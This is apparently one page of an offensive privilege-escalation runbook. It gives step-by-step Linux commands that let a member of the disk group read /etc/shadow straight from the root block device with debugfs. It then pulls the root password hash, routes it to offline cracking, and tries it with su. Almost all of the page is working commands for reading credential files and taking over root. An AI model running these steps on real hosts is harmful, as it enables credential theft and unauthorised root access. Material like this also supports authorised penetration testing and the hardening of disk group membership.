# LPRIV-20. Disk group read of a protected file

**Run this when:** `id` shows `disk`, or a block device is readable/writable by the current user.

## Confirm the block-device boundary

Disk group and block devices:

```bash
id
lsblk -f 2>/dev/null || df -hT
findmnt -no SOURCE /
lsblk -o NAME,PATH,FSTYPE,MOUNTPOINT
ls -l /dev/mapper/ /dev/sd* /dev/vd* /dev/nvme* 2>/dev/null
```

**Look for:** the exact `SOURCE` mounted at `/` if the target file is under `/etc` or `/root`. `lsblk -f` names the filesystem, while `findmnt` and the `PATH` column show its device path. An `LVM2_member` partition contains a logical volume; use the mapped filesystem device shown for `/`, not the containing partition.

Resolved device permissions:

```bash
ls -lL -- "$(findmnt -no SOURCE /)"
```

For a file on another mount, identify that file's filesystem before choosing a device. `debugfs` applies to ext2/3/4 filesystems.

## Verify the filesystem, then read one protected file

**If found:** use the exact readable ext2/3/4 device identified above. First compare a known file with the live host to confirm that `debugfs` is reading the intended filesystem. `debugfs` is read-only unless `-w` is specified.

Verify a known file:

```bash
debugfs -R 'cat /etc/passwd' '<FILESYSTEM_DEVICE_SHOWN_FOR_ROOT>'
```

If the expected accounts appear, read the protected file from the same device.

Read protected file:

```bash
debugfs -R 'cat /etc/shadow' '<FILESYSTEM_DEVICE_SHOWN_FOR_ROOT>'
```

**Look for:** a usable root hash in the `root:` entry. Keep the hash private. Send that one line to [PASS-02](./pass-02.md) for offline cracking; if a password is recovered, test it once with `su - root` and verify the changed identity at [LPRIV-15](./lpriv-15.md). If `/etc/shadow` is not on the selected filesystem or the read fails, check the device and mount mapping again before drawing a conclusion. `disk` also grants write access to the device, so leave `debugfs -w` unused.
